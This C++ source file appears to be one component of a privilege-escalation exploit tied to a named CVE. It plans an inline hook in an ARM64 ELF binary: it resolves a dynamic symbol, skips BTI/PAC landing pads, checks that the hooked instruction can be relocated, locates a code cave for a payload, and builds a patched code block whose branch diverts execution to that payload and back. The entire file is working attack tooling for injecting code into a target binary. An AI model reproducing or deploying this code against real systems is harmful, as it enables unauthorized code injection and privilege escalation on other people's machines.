#include "session/backend/cve_2026_145930/hook_planner.hpp"

#include "support/bytes.hpp"
#include "support/range.hpp"

namespace lsprivilege::session::backend::dirtywrap {
    namespace {
        constexpr std::uint64_t kInstructionLength = 4;

        constexpr std::uint32_t kLandingPadBtiC = 0xD503245FU;
        constexpr std::uint32_t kLandingPadPaciasp = 0xD503233FU;
        constexpr std::uint32_t kLandingPadPacibsp = 0xD503237FU;

        using support::checked_add;
        using support::ranges_overlap;

        [[nodiscard]] bool is_recognized_landing_pad(
            std::uint32_t instruction) noexcept {
            return instruction == kLandingPadBtiC ||
                   instruction == kLandingPadPaciasp ||
                   instruction == kLandingPadPacibsp;
        }

        [[nodiscard]] HookPlanError map_symbol_error(
            elf::ElfError error) noexcept {
            switch (error) {
                case elf::ElfError::NoSymbolTable:
                    return HookPlanError::SymbolTableMissing;
                case elf::ElfError::SymbolNotFound:
                    return HookPlanError::SymbolNotFound;
                case elf::ElfError::SymbolAmbiguous:
                    return HookPlanError::SymbolAmbiguous;
                case elf::ElfError::SymbolUndefined:
                    return HookPlanError::SymbolUndefined;
                case elf::ElfError::SymbolNotExecutable:
                    return HookPlanError::SymbolNotExecutable;
                case elf::ElfError::SymbolNotFileBacked:
                    return HookPlanError::SymbolNotFileBacked;
                default:
                    return HookPlanError::InvalidImage;
            }
        }

        [[nodiscard]] HookPlanError map_cave_error(
            elf::ElfError error) noexcept {
            switch (error) {
                case elf::ElfError::InvalidLength:
                    return HookPlanError::InvalidPayloadLength;
                case elf::ElfError::InvalidPageSize:
                    return HookPlanError::InvalidPageSize;
                case elf::ElfError::NoExecutableSegment:
                case elf::ElfError::CaveNotFound:
                    return HookPlanError::CodeCaveNotFound;
                default:
                    return HookPlanError::InvalidImage;
            }
        }

        [[nodiscard]] std::expected<void, HookPlanError> encode_branch_checked(
            std::uint64_t from_vaddr, std::uint64_t to_vaddr,
            std::uint32_t &out) noexcept {
            const std::expected<std::uint32_t, elf::ElfError> encoded =
                    elf::Elf64Image::encode_branch(from_vaddr, to_vaddr);
            if (!encoded.has_value()) {
                return std::unexpected(
                        encoded.error() == elf::ElfError::BranchUnaligned
                                ? HookPlanError::BranchUnaligned
                                : HookPlanError::BranchOutOfRange);
            }
            out = *encoded;
            return {};
        }
    } // namespace

    bool hook_instruction_relocatable(
        std::uint32_t instruction) noexcept {
        if ((instruction & 0x7C000000U) == 0x14000000U) {
            return false;
        }
        if ((instruction & 0xFF000000U) == 0x54000000U) {
            return false;
        }
        if ((instruction & 0x7E000000U) == 0x34000000U) {
            return false;
        }
        if ((instruction & 0x7E000000U) == 0x36000000U) {
            return false;
        }
        if ((instruction & 0x1F000000U) == 0x10000000U) {
            return false;
        }
        const std::uint32_t literal_class =
                instruction & 0x3F000000U;
        if (literal_class == 0x18000000U ||
            literal_class == 0x1C000000U) {
            return false;
        }
        if ((instruction & 0xFE000000U) == 0xD6000000U) {
            return false;
        }
        if ((instruction & 0xFF000000U) == 0xD4000000U) {
            return false;
        }
        return true;
    }

    std::expected<HookPlacementPlan, HookPlanError> plan_hook_placement(
        const elf::Elf64Image &image, std::string_view dynamic_symbol,
        std::uint64_t payload_length, std::uint64_t page_size) noexcept {
        if (payload_length < kInstructionLength) {
            return std::unexpected(HookPlanError::InvalidPayloadLength);
        }
        if (page_size == 0 || (page_size & (page_size - 1)) != 0) {
            return std::unexpected(HookPlanError::InvalidPageSize);
        }

        const std::expected<elf::ElfSymbol, elf::ElfError> resolved =
                image.resolve_dynamic_symbol(dynamic_symbol);
        if (!resolved.has_value()) {
            return std::unexpected(map_symbol_error(resolved.error()));
        }
        const elf::ElfSymbol &symbol = *resolved;
        if (symbol.size < kInstructionLength) {
            return std::unexpected(HookPlanError::SymbolTooShort);
        }
        if ((symbol.virtual_address & 3ULL) != 0) {
            return std::unexpected(HookPlanError::HookUnaligned);
        }

        const std::span<const std::byte> image_bytes = image.bytes();
        const std::uint64_t image_size =
                static_cast<std::uint64_t>(image_bytes.size());

        std::uint64_t instruction_offset = 0;
        std::uint8_t pads_skipped = 0;
        std::uint64_t hook_file_offset = 0;
        std::uint64_t hook_vaddr = 0;
        std::uint32_t hook_instruction = 0;
        for (;;) {
            if (instruction_offset > symbol.size - kInstructionLength) {
                return std::unexpected(HookPlanError::SymbolTooShort);
            }
            std::uint64_t file_offset = 0;
            if (!checked_add(symbol.file_offset, instruction_offset,
                             file_offset)) {
                return std::unexpected(HookPlanError::AddressOverflow);
            }
            if (file_offset > image_size ||
                image_size - file_offset < kInstructionLength) {
                return std::unexpected(HookPlanError::BlockOutOfRange);
            }
            std::uint32_t word = 0;
            if (!support::read_le(image_bytes,
                                  static_cast<std::size_t>(file_offset),
                                  word)) {
                return std::unexpected(HookPlanError::BlockOutOfRange);
            }
            if (is_recognized_landing_pad(word)) {
                if (static_cast<std::uint32_t>(pads_skipped) >=
                    kMaxHookLandingPads) {
                    return std::unexpected(
                            HookPlanError::TooManyLandingPads);
                }
                ++pads_skipped;
                if (!checked_add(instruction_offset, kInstructionLength,
                                 instruction_offset)) {
                    return std::unexpected(HookPlanError::AddressOverflow);
                }
                continue;
            }
            if (!checked_add(symbol.virtual_address, instruction_offset,
                             hook_vaddr)) {
                return std::unexpected(HookPlanError::AddressOverflow);
            }
            hook_file_offset = file_offset;
            hook_instruction = word;
            break;
        }

        if ((hook_file_offset & 3ULL) != 0) {
            return std::unexpected(HookPlanError::HookUnaligned);
        }
        if (!hook_instruction_relocatable(hook_instruction)) {
            return std::unexpected(HookPlanError::UnsupportedRelocation);
        }

        const std::uint64_t in_block =
                hook_file_offset % kHookBlockSize;
        const std::uint64_t trampoline_file_offset =
                hook_file_offset - in_block;
        if (hook_vaddr < in_block) {
            return std::unexpected(HookPlanError::AddressOverflow);
        }
        const std::uint64_t trampoline_vaddr = hook_vaddr - in_block;
        if (trampoline_file_offset > image_size ||
            image_size - trampoline_file_offset < kHookBlockSize ||
            !image.file_range_in_executable_segment(
                    trampoline_file_offset, kHookBlockSize)) {
            return std::unexpected(HookPlanError::BlockOutOfRange);
        }
        std::uint64_t trampoline_vaddr_end = 0;
        std::uint64_t hook_vaddr_end = 0;
        if (!checked_add(trampoline_vaddr, kHookBlockSize,
                         trampoline_vaddr_end) ||
            !checked_add(hook_vaddr, kInstructionLength,
                         hook_vaddr_end)) {
            return std::unexpected(HookPlanError::AddressOverflow);
        }
        const std::uint64_t trampoline_file_end =
                trampoline_file_offset + kHookBlockSize;
        const std::uint64_t hook_file_end =
                hook_file_offset + kInstructionLength;

        const std::expected<elf::ElfCodeCave, elf::ElfError> cave_result =
                image.find_code_cave(payload_length, page_size, 4);
        if (!cave_result.has_value()) {
            return std::unexpected(map_cave_error(cave_result.error()));
        }
        const elf::ElfCodeCave &code_cave = *cave_result;
        if (payload_length > code_cave.length) {
            return std::unexpected(HookPlanError::CodeCaveNotFound);
        }
        std::uint64_t cave_file_end = 0;
        std::uint64_t cave_vaddr_end = 0;
        if (!checked_add(code_cave.file_offset, code_cave.length,
                         cave_file_end) ||
            !checked_add(code_cave.virtual_address, code_cave.length,
                         cave_vaddr_end)) {
            return std::unexpected(HookPlanError::AddressOverflow);
        }
        if (ranges_overlap(code_cave.file_offset, cave_file_end,
                           trampoline_file_offset,
                           trampoline_file_end) ||
            ranges_overlap(code_cave.file_offset, cave_file_end,
                           hook_file_offset, hook_file_end) ||
            ranges_overlap(code_cave.virtual_address, cave_vaddr_end,
                           trampoline_vaddr, trampoline_vaddr_end) ||
            ranges_overlap(code_cave.virtual_address, cave_vaddr_end,
                           hook_vaddr, hook_vaddr_end)) {
            return std::unexpected(HookPlanError::CaveOverlap);
        }

        const std::uint64_t last_slot_offset =
                ((payload_length - kInstructionLength) / 4ULL) * 4ULL;
        std::uint64_t payload_last_vaddr = 0;
        if (!checked_add(code_cave.virtual_address, last_slot_offset,
                         payload_last_vaddr)) {
            return std::unexpected(HookPlanError::AddressOverflow);
        }
        const std::uint64_t return_target_vaddr = hook_vaddr_end;

        std::uint32_t hook_branch = 0;
        if (const auto encoded = encode_branch_checked(
                    hook_vaddr, code_cave.virtual_address, hook_branch);
            !encoded.has_value()) {
            return std::unexpected(encoded.error());
        }
        std::uint32_t scratch = 0;
        if (const auto encoded = encode_branch_checked(
                    hook_vaddr, payload_last_vaddr, scratch);
            !encoded.has_value()) {
            return std::unexpected(encoded.error());
        }
        if (const auto encoded = encode_branch_checked(
                    code_cave.virtual_address, return_target_vaddr,
                    scratch);
            !encoded.has_value()) {
            return std::unexpected(encoded.error());
        }
        if (const auto encoded = encode_branch_checked(
                    payload_last_vaddr, return_target_vaddr, scratch);
            !encoded.has_value()) {
            return std::unexpected(encoded.error());
        }

        HookPlacementPlan plan;
        plan.symbol = symbol;
        plan.landing_pads_skipped = pads_skipped;
        plan.original_instruction = hook_instruction;
        plan.hook_vaddr = hook_vaddr;
        plan.hook_file_offset = hook_file_offset;
        plan.trampoline_file_offset = trampoline_file_offset;
        plan.trampoline_vaddr = trampoline_vaddr;
        plan.in_block_position = static_cast<std::uint8_t>(in_block);
        plan.code_cave = code_cave;
        plan.hook_branch = hook_branch;
        const std::size_t block_base =
                static_cast<std::size_t>(trampoline_file_offset);
        for (std::size_t index = 0; index < kHookBlockSize; ++index) {
            plan.original_block[index] = image_bytes[block_base + index];
            plan.patched_block[index] = image_bytes[block_base + index];
        }
        for (unsigned int index = 0; index < 4; ++index) {
            plan.patched_block[static_cast<std::size_t>(in_block) + index] =
                    static_cast<std::byte>(
                            (hook_branch >> (8U * index)) & 0xFFU);
        }
        return plan;
    }

    bool hook_plan_fits_image(const elf::Elf64Image &image,
                              const HookPlacementPlan &plan,
                              std::uint64_t payload_length) noexcept {
        if (payload_length < kInstructionLength) return false;
        const std::uint64_t image_size =
                static_cast<std::uint64_t>(image.bytes().size());
        if (plan.code_cave.length < payload_length) return false;
        if (plan.code_cave.file_offset > image_size ||
            payload_length > image_size - plan.code_cave.file_offset) {
            return false;
        }
        if (plan.trampoline_file_offset > image_size ||
            kHookBlockSize >
                    image_size - plan.trampoline_file_offset) {
            return false;
        }
        if (static_cast<std::uint64_t>(plan.in_block_position) >
            kHookBlockSize - kInstructionLength) {
            return false;
        }
        return true;
    }
} // namespace lsprivilege::session::backend::dirtywrap
